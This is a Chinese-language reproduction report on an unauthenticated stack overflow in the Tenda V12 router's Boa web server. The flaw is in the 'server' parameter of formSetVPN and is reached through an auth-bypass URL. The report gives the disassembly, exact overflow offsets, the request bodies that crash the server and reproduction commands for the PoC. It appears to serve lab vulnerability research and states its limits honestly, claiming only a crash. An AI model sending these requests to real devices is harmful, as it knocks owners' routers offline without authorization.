# VULN-v12-sweep2-formsetvpn-server —— Tenda V12 V56.1.1.11 `/boaform/formSetVPN` `server` 参数栈溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；MIPS32 大端 /
  uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求「深入挖掘超危与高危，直到找不到为止」（切片 2 内存破坏类穷尽扫，
  本报告是其第 3 个新 PASS）。非单 CVE 种子流程，未做 NVD 扩展。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formSetVPN`（boa `0x43d434`，
  URL `/boaform/formSetVPN`）
- 触发：未授权 `POST /boaform/adminX/boaform/admin/formSetVPN`（使用 `REPORT-VULN-v12-misc-authbypass.md`
  的 `auth_authorize` 前缀边界缺陷）带 `clientEn=1`、`clientType=pptp`、非空 `server`（504 字节）、
  `userName`、`password`、`defGateway`；普通路径 `/boaform/formSetVPN` 未登录时被 Boa 302 到
  `/admin/login.asp`（对照）
- 前置状态：`formSetVPN` 先 `mib_chain_get(0x18f, 0, ...)` 读一条已存在的 VPN 记录，读不到就回
  「Configuration error, please try again!」。实验室默认配置里没有 VPN 记录，因此 PoC 先用另一个
  未授权 handler `formPPtP` 的 `addPPtP` 分支（`/boaform/adminX/boaform/admin/formPPtP`，
  `mib_chain_add(0x18f)` @ `0x43b034`）建一条记录；已配置 VPN 的真实设备无需这一步。
- 可观察现象（对照 → 触发）：
  - 对照 A：未授权 `POST /boaform/formSetVPN`（同 payload）→ `302` `/admin/login.asp`，Boa 存活
  - 前置 + 可达证明：绕过路径 `formPPtP addPPtP=1` → `200`；随后 `formSetVPN` 短 server `1.2.3.4`
    → `200` 且 body `"errCode": 0`（`0x18f` 记录已存在、handler 路径已走通）
  - 对照 B：绕过路径 + `server=503 字节`（NUL 落在 saved `$fp` 前 1 字节）→ `HTTP 200`（`errCode 0`），Boa 存活
  - 触发：绕过路径 + `server=504 字节` → **连接无响应被关闭**，随后 3 次
    `GET /admin/login.asp` 全部连接失败（Boa 进程已死）
- 证据（本目录）：
  - `evidence/VULN-v12-sweep2-formsetvpn-server.pcap` —— 151 帧真实抓包（51,108 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-sweep2-formsetvpn-server.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 静态反汇编、pcap 逐流摘要、实测阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- **不需要**管理员会话：`formSetVPN` 自身没有认证检查。普通路径 `/boaform/formSetVPN` 未登录被
  Boa 的 Auth 网关 302 到 `/admin/login.asp`（对照 A），但 `auth_authorize` 前缀边界缺陷
  （`REPORT-VULN-v12-misc-authbypass.md`）让
  `/boaform/adminX/boaform/admin/formSetVPN` 以 `strstr(path, "/boaform/admin/")` 取到
  `formSetVPN` 并在无会话状态下执行。
- 需要字段：`clientEn` 经 `atoi()` 必须为 1（`0x43d534 bne $v0,$t8,0x43df64` 否则直接退出）；
  `clientType` 必须为字符串 `pptp`（`0x43d6f4 bnez` 走别的分支）；`server`、`userName`、`password`
  首字节均非零（`0x43d640..0x43d668`）；`mib_get(0xdc)`、`mib_get(0xdd)`、
  `mib_chain_get(0x18f, 0)` 均须成功（否则回「Configuration error, please try again!」）。
- 触发阈值（实测）：`server` 504 字节。栈布局（静态）：
  - 帧：`addiu $sp,$sp,-0x2b8`，`sw $ra,0x2b4($sp)`，`sw $fp,0x2b0($sp)`（0x43d440..0x43d448）
  - 拷贝目的：`fp+0xb8`（`addiu $t8,$fp,0xb0` + `addiu $t8,$t8,8`，0x43d92c..0x43d930）
  - saved `$fp` 距目的 0x2b0-0xb8 = **0x1f8 = 504** 字节；saved `$ra` 距目的 0x1fc = 508 字节
  - 504 字节输入使 NUL 正落在 saved `$fp`（低字节被清零），函数返回时 `$fp` 被破坏 → Boa 崩溃
- 证据强度边界（如实）：
  - 本报告证明的是**内存破坏 → 进程崩溃（DoS）**；未构造可控 `$ra`/ROP，不声称 RCE 或控制流劫持。
  - 触发崩溃后，本实验镜像的 supervisor 不会自动拉起 Boa（见 §3 差异 3）；同一容器复跑前
    需要 `docker restart`。`repro-verify.sh` 重跑前已重启容器。
  - 同 handler 的 `userName`（`strcpy(fp+0x130)`，saved `$fp` 偏移 0x180 = 384）与
    `password`（`strcpy(fp+0x14f)`，偏移 0x161 = 353）也是同型无界拷贝，本 PoC 只触发先执行的
    `server`（见 §7）。
  - 本 PoC 的 `0x18f` 记录由未授权 `formPPtP addPPtP` 现场建立（依赖 `formPPtP` 的
    `mib_chain_add(0x18f)`）；未在「设备已有 VPN 配置」的真实设备上验证。
  - 未测真机固件（仅 qemu-mips-static + chroot 镜像）。

## 3. 复现环境

- 镜像 digest：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，`docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'`
  自发现）。
- 启动：`docker run -itdP --name v12b <image>`（`-P` 随机宿主端口，`docker port v12b 80/tcp`
  现查；无额外权限）。就绪约 1–2 秒（`HEALTHCHECK` 打 `/admin/login.asp`）。
  **注意**：`docker restart v12b` 之后 `-P` 的宿主端口会**变化**（本轮实测 56942 → 56955），
  每次重启后必须重新 `docker port v12b 80/tcp` 取端口。
- 与真实设备的差异（均为仿真垫片，厂商 `boa` 原样未改）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁；MIB 播种默认凭据 `admin`/`admin`（本漏洞不依赖）。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：判活命令
     `/busybox ps | /busybox grep -q 'qemu-mips-static /bin/boa'` 会匹配到 `grep` 自身命令行，
     所以 supervisor 永远认为 Boa 还活着。复跑前必须 `docker restart`。
  4. 厂商 `boa` 未改动；本漏洞不依赖任何配置改动（`0x18f` 记录由 PoC 自己经未授权接口建立）。

## 4. 复现步骤（可重跑）

```bash
# 0) 起环境
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12b "$IMG"
PORT=$(docker port v12b 80/tcp | sed 's/.*://')
#    等 /admin/login.asp 200（约 1–2 秒）

# 1) 抓包（macOS 手工流程；状态在 ~/.cache/vuln-repro-capture/<ID>）
bash $KIT/scripts/capture-pcap.sh start VULN-v12-sweep2-formsetvpn-server --port $PORT --iface lo0 --max-secs 12
#    记下 STARTED 行的 nonce（本报告为 RV-fc2c2a017e42dd0a40191631）

# 2) 跑 PoC（REPRO_NONCE 带进每个请求的 X-Repro-Nonce 头）
REPRO_NONCE=<nonce> python3 poc/vuln-v12-sweep2-formsetvpn-server.py --target "http://127.0.0.1:$PORT"
#    → 8 项 check 全 PASS，末行 REPRO_VERDICT: PASS ...；Boa 被崩溃

# 3) 停包并归档
bash $KIT/scripts/capture-pcap.sh stop VULN-v12-sweep2-formsetvpn-server --summary
bash $KIT/scripts/capture-pcap.sh archive VULN-v12-sweep2-formsetvpn-server \
     evidence/VULN-v12-sweep2-formsetvpn-server.pcap        # 与其它写者串行化（withlock）
bash $KIT/scripts/capture-pcap.sh discard VULN-v12-sweep2-formsetvpn-server

# 4) 重启容器（崩溃的 Boa 不会自愈），取新端口
docker restart v12b
PORT=$(docker port v12b 80/tcp | sed 's/.*://')
#    等 /admin/login.asp 200

# 5) 动态验证 + 写回 MANIFEST（withlock 包住）
python3 coordination/withlock.py bash $KIT/scripts/repro-verify.sh \
     poc/vuln-v12-sweep2-formsetvpn-server.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-sweep2-formsetvpn-server --nonce <nonce> \
     --report REPORT-VULN-v12-sweep2-formsetvpn-server.md --update-manifest
#    → REPRO_VERIFY: PASS（PoC 会再次崩溃 Boa；下一步候选前需再 docker restart）

# 6) 写报告后跑 delivery-check.sh
```

## 5. 判定依据（证据）

### 5.1 静态根因（厂商 `/bin/boa`，未改动；sha256 `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`）

`formSetVPN`（`0x43d434`）：

```
0x43d534  bne   $v0,$t8,0x43df64                     ; clientEn(atoi) 必须 == 1
0x43d650  lw    $t8, 0x24($fp)                       ; server 值（boaGetVar "server"）
0x43d658  beqz  $t8, 0x43d670                        ; server[0] 非零
0x43d668  bnez  $t8, 0x43d6ac                        ; server/userName/password 非空才继续
0x43d6f4  bnez  $t8, 0x43dafc                        ; clientType == "pptp"
0x43d8d8  jalr  mib_chain_get(0x18f, 0, fp+0xb0)     ; 读已有 VPN 记录，失败→报错
0x43d8e8  bnez  $t8, 0x43d92c                        ; 记录存在才继续
0x43d92c  addiu $t8, $fp, 0xb0
0x43d930  addiu $t8, $t8, 8                          ; dst = fp+0xb8
0x43d944  jalr  strcmp(fp+0xb8, server)              ; 与旧值不同才拷
0x43d974  jalr  strcpy(fp+0xb8, server)              ; 无界拷贝
```

栈帧（`0x43d440..0x43d448`）：`addiu $sp,$sp,-0x2b8`；`sw $ra,0x2b4($sp)`；`sw $fp,0x2b0($sp)`。
`saved $fp` 距拷贝目的 0x2b0-0xb8 = 0x1f8 = 504 字节；`saved $ra` 距目的 0x1fc = 508 字节。

同 handler 的 `userName` → `strcpy(fp+0x130)`（0x43d9d0）、`password` → `strcpy(fp+0x14f)`
（0x43da2c 附近）也是同型无界拷贝；本报告只验证了先执行的 `server`（见 §7）。

前置记录来源：`formPPtP` 的 `addPPtP` 分支 `mib_chain_add(0x18f)`（0x43b034）；另一未授权
`formPPtP` 入口。

### 5.2 PCAP

- 文件：`evidence/VULN-v12-sweep2-formsetvpn-server.pcap`
- 帧数：151，字节数：51,108
- sha256：`e6f7c396edd0cd9a4043ea0691f45370e8493f71504c673d283e16a85f59f38a`
- 本次运行 nonce：`RV-fc2c2a017e42dd0a40191631`（MANIFEST `nonce` 字段；pcap 原始字节中出现 14 次
  —— 来自每个请求的 `X-Repro-Nonce` 头，证明抓包来自本次 PoC 运行）
- 会话摘要：14 条 TCP 会话；最后 3 条只有 SYN/SYN-ACK/ACK（对端无 HTTP 响应，Boa 已死）
- HTTP 请求/响应序列（`tshark -Y http.request/http.response`）：

| 帧 | 请求 | 响应码 | 说明 |
|---|---|---|---|
| 5 | GET `/admin/login.asp` | 200（frame 9） | 基线：Boa 在线 |
| 17 | GET `/easySet.html` | 302（frame 21） | setup：未授权 |
| 29 | POST `/boaform/formSetVPN`（server 504 B） | 302（frame 33） | **对照 A**：普通路径被拦，handler 不执行 |
| 41 | GET `/admin/login.asp` | 200（frame 45） | 对照 A 后 Boa 存活 |
| 53 | POST `/boaform/adminX/boaform/admin/formPPtP`（addPPtP=1，短配置） | 200（frame 57） | 前置：建 `0x18f` 记录 |
| 65 | GET `/admin/login.asp` | 200（frame 69） | 存活 |
| 77 | POST `/boaform/adminX/boaform/admin/formSetVPN`（server 1.2.3.4） | 200（frame 81，`"errCode": 0`） | 可达证明：路径已走通 |
| 89 | GET `/admin/login.asp` | 200（frame 93） | 存活 |
| 101 | POST `/boaform/adminX/boaform/admin/formSetVPN`（server 503 B） | 200（frame 105，`"errCode": 0`） | **对照 B**：边界长度，handler 执行 |
| 113 | GET `/admin/login.asp` | 200（frame 117） | 对照 B 后 Boa 存活 |
| 125 | POST `/boaform/adminX/boaform/admin/formSetVPN`（server 504 B） | **无响应** | **触发**：连接被关闭 |
| 135 / 141 / 149 | GET `/admin/login.asp` | 连接失败 | Boa 已死 |

请求体实测（pcap 原文）：frame 29 = `clientEn=1&clientType=pptp&server=<504×A>&userName=u&password=p&defGateway=0`
（Content-Length 573）；frame 53 = `addPPtP=1&server=1.2.3.4&username=u&password=p&auth=0&enctype=0&defaultgw=0`
（Content-Length 75）；frame 77 = `clientEn=1&clientType=pptp&server=1.2.3.4&userName=u&password=p&defGateway=0`
（Content-Length 76）；frame 101 = 同结构 `server=<503×A>`（Content-Length 572）；
frame 125 = 同 frame 29（Content-Length 573），响应为空。

### 5.3 关键响应

- 触发（frame 125）：TCP 连接被对端关闭，无任何 HTTP 响应字节（`raw=0`）。
- 触发后：3 次 `GET /admin/login.asp` 均 `connect-failed`（`ConnectionRefusedError`），
  Boa 进程已死。
- 对照 B（frame 101）：`HTTP/1.0 200 OK`、body `{\n\t"errCode":\t0\n}`（handler 正常返回），
  随后 `GET /admin/login.asp` 200。
- 可达证明（frame 77）：`HTTP/1.0 200 OK`、body `"errCode": 0`（`0x18f` 记录由 frame 53 建好）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | GET `/admin/login.asp` | 200 | 200 |
| setup | GET `/easySet.html` | 302 login | 302 `/admin/login.asp` |
| 对照 A | 未授权 POST `/boaform/formSetVPN`，server 504B | 302 login，handler 不执行，Boa 存活 | 302 `/admin/login.asp`，随后 200 存活 |
| 前置 | 绕过路径 formPPtP addPPtP=1 | 200，建 `0x18f` 记录 | 200，随后 formSetVPN 短值返回 errCode 0 |
| 可达证明 | 绕过路径 formSetVPN，server=1.2.3.4 | 200 `errCode: 0` | 200 `errCode: 0` |
| 对照 B | 绕过路径 POST，server 503B | 200，Boa 存活 | 200（`errCode: 0`），随后 200 存活 |
| **触发** | 绕过路径 POST，server 504B | 连接关闭，Boa 死亡 | 无响应，3 次探测 connect-failed |
| 复现 | `repro-verify.sh` 重跑 | REPRO_VERIFY: PASS | （见 MANIFEST `verdict`/`verified_at`） |

判定标准：对照（普通路径）被拦且 handler 不执行；边界对照（503B）不崩溃；触发（504B）因
NUL 落在 saved `$fp` 导致 Boa 退出 → PASS。`repro-verify.sh` 复核结论：`REPRO_VERIFY: PASS`
（8/8 checks，退出码 0）。

## 7. 没测 / 未成功的部分（如实边界）

- 只证明到**崩溃（DoS）**：未构造可控 `$ra`（距目的 508 字节）、未做 ROP/可控跳转，不声称 RCE。
- 同 handler 的 `userName`（`strcpy(fp+0x130)`，saved `$fp` 偏移 384）与 `password`
  （`strcpy(fp+0x14f)`，偏移 353）也是同型无界拷贝，本 PoC 只触发先执行的 `server`；未单独出 PoC。
- `0x18f` 前置记录依赖未授权的 `formPPtP addPPtP` 现场建立；未在已有 VPN 配置的真实设备上验证。
- 未验证真实硬件固件（仅实验镜像 qemu-mips-static + chroot）。
- 崩溃后容器需 `docker restart`（见 §3 差异 3）；重跑前须重新取端口。
- 未逐一枚举绕过路径的其它同义写法（只用了 `adminX` 这一种，已在 authbypass 报告中记录）。

## 8. 参考

- 同目录 `REPORT-VULN-v12-misc-authbypass.md`（未授权可达前置：`auth_authorize` `0x42122c`，
  `handleForm` `strstr(path, "/boaform/admin/")` `0x42343c`）
- 同目录 `REPORT-VULN-v12-sweep2-formpptp-server.md`（同型 strcpy 溢出，本线第 1 个 PASS）
- 同目录 `REPORT-VULN-v12-sweep2-formurl-urlfqdn.md`（同型 strcpy 溢出，本线第 2 个 PASS）
- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；`boa` sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`
